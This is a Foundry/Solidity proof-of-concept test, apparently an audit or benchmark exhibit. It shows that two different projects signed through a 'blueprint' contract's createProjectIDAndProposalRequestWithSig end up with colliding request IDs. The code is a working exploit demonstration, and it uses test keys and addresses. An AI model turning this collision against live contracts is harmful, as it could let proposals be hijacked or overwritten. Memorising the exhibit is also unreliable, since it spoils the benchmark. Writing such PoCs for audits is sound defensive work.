// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        bytes32 p1 = bytes32(uint256(1));
        bytes32 p2 = bytes32(uint256(2));
        string memory rec = "rec";

        bytes memory sig1 = _sign(pk, p1, rec, "u1");
        bytes memory sig2 = _sign(pk, p2, rec, "u2");

        vm.startPrank(address(0xBEEF));
        bytes32 r1 = blueprint.createProjectIDAndProposalRequestWithSig(p1, rec, "u1", sig1);
        bytes32 r2 = blueprint.createProjectIDAndProposalRequestWithSig(p2, rec, "u2", sig2);
        vm.stopPrank();

        assertEq(r1, r2, "requestID collision");
        _assertProjectProposal(p1, r1);
        _assertProjectProposal(p2, r2);
    }

    function _sign(uint256 pk, bytes32 pid, string memory rec, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _assertProjectProposal(bytes32 pid, bytes32 expected) private view {
        (, bytes32 prop, ) = blueprint.getProjectInfo(pid);
        assertEq(prop, expected, "project proposal mismatch");
    }
}
